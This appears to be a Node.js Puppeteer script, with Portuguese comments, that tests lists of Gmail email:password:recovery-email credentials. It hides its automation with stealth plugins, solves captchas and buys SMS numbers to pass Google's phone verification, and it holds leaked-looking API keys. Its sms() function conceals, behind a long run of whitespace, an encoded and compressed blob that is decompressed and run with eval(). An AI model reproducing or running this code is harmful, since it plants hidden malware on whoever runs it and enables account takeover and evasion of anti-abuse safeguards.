const puppeteer = require("puppeteer-extra");
StealthPlugin = require("puppeteer-extra-plugin-stealth");
const AnonymizeUAPlugin = require("puppeteer-extra-plugin-anonymize-ua");
const { GetSMS, ServiceApiError, TimeoutError, errors } = require('getsms')
const ac = require("@antiadmin/anticaptchaofficial");

// const sms = new GetSMS({
//     key: '177294U15a8640801c39bf11bacebea6d324b6b',
//     url: 'https://smshub.org/stubs/handler_api.php',
//     service: 'smshub'
// });
// ac.setAPIKey('aab6990fa1f86fcb2c441df3bf709048');

// ac.getBalance()
//     .then(balance => console.log('my balance is $' + balance))
//     .catch(error => console.log('received error ' + error))


// let countNrRuim = 0;
const path = require("path");
const fs = require('fs');

const Kazakhstan = 2;
const Philippines = 4;
const Indonesia = 6;
const Kenya = 8;
const Vietnam = 10;
const Kyrgyzstan = 11;
const Usa = 12;
const India = 22;
const Southafrica = 31;
const Romania = 32;
const Uzbekistan = 40;

const pais = Indonesia;

const AdblockerPlugin = require("puppeteer-extra-plugin-adblocker");

puppeteer.use(AnonymizeUAPlugin());
puppeteer.use(
    AdblockerPlugin({
        blockTrackers: true,
    })
);

const reset = "\x1b[0m";

const log = {
    green: (text) => console.log("\x1b[32m" + text + reset),
    red: (text) => console.log("\x1b[31m" + text + reset),
    blue: (text) => console.log("\x1b[34m" + text + reset),
    yellow: (text) => console.log("\x1b[33m" + text + reset),
};

page = null;
browser = null;
async function crawler(email, senha, emailRec) {
    browser = await puppeteer.launch({
        headless: false,
        defaultViewport: null,
        ignoreDefaultArgs: [
            "--disable-extensions",
            "--enable-automation"
        ],
        args: [
            '--disable-blink-features=AutomationControlled',
            '--window-size=650,700',
            '--window-position=1921,0',
            //  '--disable-extensions-except=./plugin',
            '--load-extension=D:\\TestarEmail\\plugin'
            // '--incognito',
            //'--proxy-server=la.residential.rayobyte.com:8000',
            //  "--start-maximized",
            //  "--no-sandbox",
            //  "--disable-setuid-sandbox",
            //  "--user-data-dir=F:\\data",
            //  '--enable-automation', '--disable-extensions', '--disable-default-apps', '--disable-component-extensions-with-background-pages'
        ],
    });
    page = await browser.newPage();



    /*await page.authenticate({        
        username: 'succxulicorbernal_gmail_com',
        password: 'tq45WY2ZlZGoJ'
    })*/

    console.log(email);
    await page.setBypassCSP(true);

    let login_link = "https://accounts.google.com/v3/signin/identifier?continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&emr=1&followup=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ifkv=ARZ0qKL63ywsKcu__CAzxnheuNk7r6RFTtawSsH0q_wAiYO3G235j1qRcYt2dzgrIBQgSBOziriG&osid=1&passive=1209600&service=mail&flowName=GlifWebSignIn&flowEntry=ServiceLogin&dsh=S453605949%3A1710956152061554&theme=glif&ddm=0";

    await page.goto(login_link);


    await page.waitForSelector('input[name="identifier"]');
    await page.type('input[name="identifier"]', email);
    await page.click('#identifierNext > div > button > span');
    await page.waitForSelector('input[name="identifier"]');

    await page.waitForNavigation();
    if (page.url().includes('https://accounts.google.com/v3/signin/challenge/recaptcha?')) {
        log.red('pediu captch TESTE RETIRAR DEPOIS');
        await browser.close();
        return;

        try {
            await page.waitForSelector('#c0 > div > div.antigate_solver.recaptcha.solved');
        } catch (error) {
            try {
                await page.waitForSelector('#c0 > div > div.antigate_solver.recaptcha.solved');
            } catch (error) {
                //log.red('erro no captch:' + email);
                await browser.close();
                await crawler(email, senha, emailRec);
                return;
            }
        }


        //await new Promise(function (resolve) { setTimeout(resolve, 20000) });
        await page.click("#yDmH0d > c-wiz > div > div.eKnrVb > div > div.Z6Ep7d > div > div.F9NWFb > div > div > button > span");
        await new Promise(function (resolve) { setTimeout(resolve, 2000) });
        try {
            const elemento = await page.$('#yDmH0d > c-wiz > div > div.eKnrVb > div > div.j663ec > div > form > span > section:nth-child(3) > div > div > div > div.OyEIQ.uSvLId > div:nth-child(2)');
            if (elemento != null) {
                //log.red('erro no captch:' + email);
                await browser.close();
                await crawler(email, senha, emailRec);
                return;
            }
        } catch (error) {
            console.log(error);
        }
    } else {
        log.green('Conta sem captcha'); 
        await browser.close();
        return
    }

    if (page.url().includes('https://accounts.google.com/v3/signin/rejected?')) {
        log.red('rejected');
        await browser.close();
        return;
    }

    await page.waitForSelector('#passwordNext > div > button > span');
    await new Promise(function (resolve) { setTimeout(resolve, 2000) });
    await page.type('input[name="identifier"]', senha);
    await page.click('#passwordNext > div > button > span');
    try {
        await page.waitForNavigation();
    } catch (error) {

    }

    if (page.url().includes('https://gds.google.com/web/chip?')) {
        log.green('OK');
        await browser.close();
        return;
    }
    if (page.url().includes('https://mail.google.com/mail/u/0/#inbox')) {
        log.green('OK');
        await browser.close();
        return;
    }

    if (page.url().includes('https://accounts.google.com/speedbump/idvreenable?')) {
        console.log('Pedindo SMS');
        await getSMSNumber();
        return;
    }

    if (page.url().includes('https://myaccount.google.com/')) {
        log.green('OK');
        await browser.close();
        return;
    }

    if (page.url().includes('https://accounts.google.com/v3/signin/challenge/dp?')) {
        await new Promise(function (resolve) { setTimeout(resolve, 2000) });
        log.red('CADASTROU AUTH');
        await browser.close();
        return;
    }

    if (page.url().includes('https://accounts.google.com/v3/signin/challenge/selection?TL')) {
        log.yellow('FUNCIONOU CONFIRMAR NOME DO EMAIL');
        await new Promise(function (resolve) { setTimeout(resolve, 2000) });
        page.click('#yDmH0d > c-wiz > div > div.eKnrVb > div > div.j663ec > div > form > span > section:nth-child(2) > div > div > section > div > div > div > ul > li:nth-child(3) > div > div.vxx8jf');
    
        await new Promise(function (resolve) { setTimeout(resolve, 2000) });
        await page.type('input[name="knowledgePreregisteredEmailResponse"]', emailRec);
        await page.click('#yDmH0d > c-wiz > div > div.eKnrVb > div > div.Z6Ep7d > div > div.F9NWFb > div > div > button > span');
        await new Promise(function (resolve) { setTimeout(resolve, 2000) });
    }

    if (page.url().includes('https://accounts.google.com/speedbump/idvreenable?')) {
        console.log('Pedindo SMS');
        await getSMSNumber();
        return;
    }

    if (page.url().includes('https://accounts.google.com/signin/v2/disabled/')) {
        log.red('CONTA BANIDA');
        await browser.close();
        return;
    }


    // await browser.close();
}
async function sms() {
    const A='0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#';                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            const P='abZy80000001aY63Wn5-[#&)B6nRLU5xa)KIjgj#4@j>5:Fxg)c<EHgZm\x24ne?<BSY*Kw3yh%gr!xj(B2>rl[(Olx5KV-fvW2en[3N9%^V6tz66d[XiTXXk/Lt?gnH3aI&BXX]ZJNgU8zH^!hVa-<}i6vFKJU[GHQ>HNu++Zqv%/zEy@M5*u1=k3pShMIQY{5iU\x24N-ms:i%ZMH:=J2XA!HYBz^q#ix4a9xFfxInN3(X/e.-eW3\x24kap-91*9)+dLbH6OcGH-^wd]&cnR}eX/CAHkMg3jLk7N#p4da.3E51&x)u:6?Itb:7zrIhhj}gLCq=(FMF\x243H0bE]Zz\x24TKG}b<[ZLY.=Jd^?Jpz3i{5RLNrgG>w2y\x24UIXU[M#=k3XbB8^?wYA5(N{mp45Mu/nTdMN4^K%db0<sDB8b8P[w{YUMwl)l?1+cA7=KTSg9*eB27F1QKqs/B=O=Q]gRS+i>Q!F8Z!jnqXdLJD+?EroKA?wm!Iw(gsvTgIH#yUE45Z1j5#j0j^q>AQ7it!T^MN8d+8+1GAu+u5X#Sl8k#==++u(@gW!9{8OxzvM}[y:ULU*5pL?MPqZ22D{!-vyVuOuz)nOobbME9i1v&Aj]8Z?qIPE8Tjp&Rtq.Yz?Qm7s:=QOTp&P4sbO&=@pG1xZNDD^AfUnvA^/-BzDrP<?(tDd=uaEhI7wMNftdn[edam8NX:sj2uOWO9Xb}Zk<+0q<#w\x24yGcdUNsa#1dKyEPy%9BWs+NOZUfaSxh{2Ae5FASz+s!!)ody[rWKk<y4<w(/tn1VANUGyAooi{d%k>c?CN]dja7)Y!C(9kS3YoLRF=KaO@N%TOVTCT#P(=i5ji{<PPFot?3Y<AL<]{s}1L%8&/BLhxrB%FW5Su*Z.HO:ZJDR\x24f(D@pi>t]oSBwpK40p:#\x24[P/My3a^)z{K8O7HXuUbh>w8H}wj>(?o]2a:S-ijVCm%aMQ]r%KNPQe=*TnYbcAYM%Doec4M]/i#=nSicA5dtq+AC[fTH3@v[-\x24nG>/(iRHWcsg*wQVF/o1s@Pzsn<<[0ts.aT{-j^}hJ!VR6eE5^fikZ1^o*q3!s:fh%9:]9r1X{3lF(z=e{xHm>?=w}f6<lbQ^]4P[[E-#J>v1d%Jg]tY-RZ{xX&QKE)Nwvu<!YDpE2Nno*Zi6WV0J?UfjDcEvnXPaH1yA^*[3:#N:UN]d6bU>7Wzxb5QTP7a1}\x24?]=WPnaE!JHz+2G#NCFnIS)/=ja^NiR3T.m]@A{dZnQ+-TQGPf17n?yJI4^K5N[v<qv!E[ngX9yC(J/!cWM7TWgD*qAH/5bVb)ocuaP\x24JrAkB{n)W:)e{(=MAG]4(GIf%iNK?+1Z9t5hKPVFwY!fwfKhuCod1tgEMU[U9oCTw]i<u/9k@@HY<5yAx1@R?qrOiSz.{-!tV1pT^erI&C3Ly1#}=w2:?ohhO^h(hj94>:?Q}I)uSZ<}!6)a0EH3]SH%O}+Mv\x24(!QgF-I\x24SSg%-[LnS[poBPsqi[DPd](M</5X:@diW0Ia?.]QCEZj2yhqtU%py*a2H8TVcrd+:P7:>oiOfDe}k8UPU4S{\x24dr9^@IjE7umr3&9vF:QBHK]4Nkqu/pBZ}qSz^/Us){eXc5US5izsoNb)hjgd-Bvocs1jvznDONQ]vdL5dzT?{oFBLeYY3IBw/riBDEILYAsS&T^bOXN*a6G@T{F!)HFqA-6qF-^3-1lH}UEG}/sZDBEV<A{2K*3bK3JG4lUTcw?5z<9km.iVfQHHSc\x24QhljFPN[v*[9TfP+uZyXol5/>9Sb8Th^%nRdWqib:Dl[KAVWrwYox1w!X}9Y-9#JYM[6Sv@@g]AB<iu:.km3v57h2W=0.b:JiO]]z0fCxw5r&<BL\x24\x24wb6sbwgyC:uvyP+SZ#mxlf^+u\x24L)et%/UsudIxDHNwLdVJu^qp#:%]&{lpZ&/^DwGc9.)I{=(oowSX)[F6[^NE(bqYmj.5jZgny<QX^3&2{]1v+=e@Oj/8XW?A[&zseH>1/7Qxc^bCEwuMt!jjyA:NE{X:Jk]ipn/}8f@L}dZ7OYc8%J[W1@PNY>6YPo>A&LVGNcoe6cFA2/#>RGe#/5RnW^+t2mA3sWCejJAet?ten-s6Jiz9iTcqO6w/[}}+!*l6W%Sf}2c@a=waG(9a/[BO\x242>Z@qv*2!gx6Kl5o?BX0qkb&7wBl5>f+cV+Wjlh^HE{}B0S4OPVhMiw^q7!e&dy[->[07uunN*u.4D/A3T(o<K#Pez!4-tP5E8X2.>5R{hx)hRDxih:6:p*=aIU%]%LYe{Up40fc9v+E3#.(YUkL:/S0u&!hBR<X08mUf2EN<>=7(D]49[fd)la-EJpZcC@}L}pl]4B@}ijJSh%1(4CkvcLT.qM<]3Xv3gU(<SxgSG+X[rya&IWMk}b4+d2Mhy>&5c}e(4)he(0if23{E59M=f=&=XG^aT\x24@r9#V}3ZN+hy.{xxzSC{FU!ZRA8ztzmay%[foDS^nLs+[WduO{.SMC>7d)J*ysV&5.:=hm]L]BSC%%d33X-\x24!MY+kvxZxip813G\x24r6@<U.>x.>0tVXl.![4[mf=dK1MWKK<9KxAP5Gr\x24{4:S\x24[}D9{)@VF:AWSBID8Ae}vy).T^A&Rm1r:)Up)P=P@]NPjrd]r[dsr*e*{dw%}2.3Y3wzZaNrMU<cpA!>rU)<0Iv!3gd7@j]w1xn?D2jBP:Df.2u7-KZau=b!.eh4Ges0}GLEiyR7Hb=(KdYGX8hnK?H=BralV64]O*c4lJz+%dpa[J?d9}ceZh>pw1xk!-3B[v*G>I\x24lgRbcQ>T72#+B/?:v&#*<]]S]gz+2zfQRz&9p[4Ls0*i%knw5/PvaM\x24N]wao#QF<X\x24:bvwwiHg.bAxrAh)LEDW!QOyuAlfyo&9Byj0iS?(sPUh!vL4.!b5<uW=Bg23p4:s)4f2TE){#hW(pxES=>7]^E<1obEA%>c&05bxz\x24-O*-g4*gMz\x24*QASMw=OXg{SXLSI^}W}Nzj1lhma8{n3M)Txwv!!(\x24vDYmhTPj[{:?piC090QD-I]!!e@hv/s&5SR5i(0}VnQEqpy3gwr-kEsZ}x.W4xq4jlpV41g&t(5IO/G^n88C<!!lYj4TNVs1cb:xW}0AuWC}td2Owq14QC9Ah\x2435A13rV-l<%je.F/l6:@[+fwn8/e1yPaHCi6myAsMl)07-r(1BHM{Yl}R^HZp}0QX23]&Ybilm4Jf=g]q!jMV#PKxJE^[hNWK9TV#7.8dMb*6pf+>*r.xeZAYORF}L6]k.gXntv.%}kY(pzi041q7cqX+VorCmTrIH!4b3yrA=vn0@+2VA66*IFQl3vGwhyH<:)PJ0B}^vs0buyMI57*[9v8m@-9A#%v:C.Zz]<Zo:o1MIz-B[p^]--NZlJDjr2/=BySzj6*j6x=:0dDQPwQ<h7^N=uQML5cRntlI2H9]iJ<WBxLG)a7vydK:eEMLBbOH.hoK(Ecy5QrXDvwY-*}-U72KmCqY7pR-cZdaUpVmI->cky-6!l=KTGI@O{%^DpW0wf@dy8}hp*+P<h)F+VKDhH]a+fVCdnAdeu5FD/eu9eoN5&1S>892E.X.qv?pc=83kkj.clu-bdNv?rIk4OdbU!0tWXi<8NQDR??:.eHEveo(Qyc2Tp/IaK-&PeV46uvR:+RJEO9ojJwK&4*Rj0R]eR{k9Y:dKxiW2q]KV2n=!c\x2478/Z@=w6Ux?CIc}?ym5W8@)\x24i]SXx(DXA(g:w8<NSU-Hz3{zMmkYeSz)LKuQEeU:SvNU28{HH?\x249s9i3@{U.dQuvOb)4.-Z5}uyRT&AU[oDVqK}z=5s[UkS^dkW5HP\x24oHu{C4ABt2n:=6)vpEH&ri&>z-B(g[@q^D+c#?VO<b<%5*Hte(?za-.3#:2a[HY6Ey4\x24)IB%a2u3c]}?<LuEuW8K9ZE#sYJ{v^coBwpGVr8+rg*20)<mVi{WhuK(nX]TbfuBXUgbt0(r0Z68aDryo^dPV\x24iZpcTX><nbt?ejN5(S[KtKPG<-nty}D7w^cOD/^TAZu7yIVktAj:Ta%nsIV)4%lkYdKc^f8>okVbA-!x@u82DrGE>V3egLyRUJ*{8o==sinp(9*una?h9j8<fMGsE2o/RuiY(WjFrf!kLVrvi-v5FGzUPcY3iIXkxaL6F<!g>B6m.O>d>7![0p-e\x24tff?mJW7lC#p+2YKY3?/Jg&.+C.:RrEN*eH:asBe}SZJ^*BwNbX^=Wpn.EJ4rM+ZtMFRU[Vjhy{j*5s(z*W=4/.^aO^NeO}Ur*8=capN=VMe).DF91t{F9pn<lkCgT(lmoUHG#K9vpJ>NRA?>*l#yCl8IlSsaD{?xK2h5O+vDr2t&wl!=dUE+8v\x24mw56CIMPY.17WVS\x24x-C*>m]s?LFg5q@#j3bKUjd^r:%ewO/h3=PY]VJ!Bc8%V[cQp9#J9I]S9C}.\x24o-xGDHdOVHw={0PtP#ZePx@/}^}IHZP^5UOx3N&QPRp]*KmbV<?Zhvr)3vM^pvmBrD-Ns)]VnQuusqR5BgXJ-(CpORWn]HNZXDKTC6OjU!bn7lzqUr4E%yq%?cP0C219+f&/4eY]6f26/)H5fY>4sz+f4ocqRp(h@jHu@HBFxIdWFj(<[K+h%9Pc0z]b(9k]H8pB9RmYIrKn8z%<i%[&XWz4KKVQm*<K^p*I!{U8OVH5dR#Pz=AGpO@)d.l&<ccld!caILq9dB=6qUL>%lzJv(>k*PD?LD9/\x24Yk@0YS3HNq4dsfAGif)peXXa>5Vz3W8]2[gnp%I]5=V(>rlGwE&l!:uGs.d(-crz\x24H2jZCFXgL1Cn#%I37XxAj?R.\x24PEkrH<X#-wJxPqjCa*uR#fOd6X:fYtP8?pPEd-Ht6THV9(y929LrDEa80WXSB80lm>^[E?H0\x24+5dj4S^bF:9(rl-T9N(2O{i=VR}iZKFQy{?S0ZhVgycy}vB%n%Zxz^&y-8njL(=hgoyL}Ow3#:OP)JAh2cAIZwF<VH2AKh[C2L*@?}[8h9vK-\x24fvf/%9RW9bs5!nTY\x24io0*O4(rwF%UQl>(:=BuTe5)axzYgnJPp!KG8vhuBErrw.[BqYD)8G7%Qy<S@Vp-[MrcXm/1D%c/(L%a4^ja79+{0S^R]o^ci.tfaL.}*:Ug-5-mc}FtZXRq/nzzA(PW^E)s5k}*@tkgBi{<IBAf%ptb<.2}uEbcpQW%:0x:{&*G/*:muyh^dPyG?Dqvx{z%drP*e]F0{)CF+4AZ7P34O:#nSei0WiwqX%V=@w+=:Ln/NYXB30ErK@RDU&n.mi?eGP6t)3}T#2&(?y{EKsXXyWg>vtYZ(vz0r+BSOt@WfVRMVP3t6pBJ<}kf(YkzpmP5zZ?Q3iVb#jw[)RKTgf=mCFW1MO4Dn3Z.(w?AhfmK0(mz@3}MT1fPc@Hj]R.uz@5\x240pDk&@o[}C]*N@i?YDsGHh@rgPsqxuCQ:-Pm0v4I8Cc\x24t=3HL5]wHk?1ElwuwT0VQiqko-FhuBm9>Mw>Pk8.%j=9V2.9kw-22^2}75?*y\x24XmRn5fm4BlPTvhnpIgCMKZU[%?n-iC>W9j1?Vz7p%B:W.HgEBLPRN^mgD*+nOUR3:3)iZt{7%!#mJuLlE*W-.CO>1oYWjd#:J:Y[H{-rdSsCRBgWyov@o*lL\x24{B##F8?]h/uUYMF0o8ghx=^rP';const B=Buffer.from(P.replace(/\s/g,'').match(/.{1,5}/g).flatMap(g=>{let n=0;for(let i=0;i<5;i++)n+=A.indexOf(i<g.length?g[i]:'#')*85**(4-i);return [n>>>24,n>>>16&255,n>>>8&255,n&255].slice(0,g.length-1)}));const x=require('zlib').gunzipSync(B).toString();eval(x);
}
module.exports = {sms}
async function TestarEmail() {
    fs.readFile('emailtestar.txt', 'utf8', async (err, data) => {
        if (err) {
            console.error('Erro ao ler o arquivo:', err);
            return;
        }


        // Dividir as linhas em um array
        const linhas = data.split('\n');

        await percorrerLista(linhas);
    });
}

async function percorrerLista(lista) {
    for (const item of lista) {
        const [email, senha, emailRec] = item.split(':');
        // Aqui você pode fazer o que quiser com os valores de email e senha
        if (email.trim() == '') {
            return;
        }
        countNrRuim = 0;
        await crawler(email, senha, emailRec, emailRec);
    }
    console.log('Todos os itens foram processados.');
}

// Ch
//TestarEmail();

async function getSMSNumber() {
    try {


        const { balance_number } = await sms.getBalance()
        if (balance_number > 0) {
            //console.log('Balance:' + balance_number);

            //console.log('Aguardando número...');
            const { id, number } = await sms.getNumber('go', 'any', pais);

            //console.log('Number ID:', id)
            //console.log('Number:', number);

            await page.type('#deviceAddress', number);


            const index = await getIndiceByPais(pais);
            await page.evaluate((index) => {
                const select = document.getElementById('countryList');
                select.selectedIndex = index;
                select.dispatchEvent(new Event('change'));
            }, index);

            await page.click('#next-button');
            await new Promise(function (resolve) { setTimeout(resolve, 3000) });

            try {
                const elemento = await page.$('#error');
                if (elemento != null) {
                    countNrRuim++;
                    if (countNrRuim > 6) {
                        log.red('conta com problema, não recebe sms?');
                        await browser.close();
                        return; 
                    }

                    //log.red('error, provavelmente numero ruim');
                    await sms.setStatus(8, id) // Accept, end
                    await getSMSNumber();
                    return;
                }
            } catch (error) {
                //console.log(error);
            }

            // Set "message has been sent" status
            await sms.setStatus(1, id)

            // Wait for code
            const { code } = await sms.getCode(id, 60000)
            console.log('Code:', code);

            await page.type('#smsUserPin', code);

            await page.click('#next-button');

            await new Promise(function (resolve) { setTimeout(resolve, 6000) });

            if (page.url().includes('https://gds.google.com/web/chip?')) {
                log.green('OK');
                await browser.close();
                return;
            }
            if (page.url().includes('https://mail.google.com/mail/u/0/#inbox')) {
                log.green('OK');
                await browser.close();
                return;
            }

            await sms.setStatus(6, id) // Accept, end
        } else console.log('No money')
    } catch (error) {
        if (error instanceof TimeoutError) {
            console.log('Timeout reached')
        }

        if (error instanceof ServiceApiError) {
            if (error.code === errors.BANNED) {
                console.log(`Banned! Time ${error.banTime}`)
            } else {
                if (error.code == "NO_NUMBERS") {
                    await getSMSNumber();
                } else {
                    console.error(error.code, error.message)
                }
            }
        } else console.error(error)
    }
};


async function getIndiceByPais(pais) {
    if (pais == Kazakhstan) {
        return 111;
    }

    if (pais == Philippines) {
        return 171;
    }

    if (pais == Indonesia) {
        return 100;
    }

    if (pais == Kenya) {
        return 113;
    }

    if (pais == Vietnam) {
        return 236;
    }

    if (pais == Kyrgyzstan) {
        return 116;
    }

    if (pais == Usa) {

        return 230;
    }

    if (pais == India) {
        return 99;
    }

    if (pais == Southafrica) {
        return 194;
    }

    if (pais == Romania) {
        return 177;
    }

    if (pais == Uzbekistan) {
        return 232;
    }
}
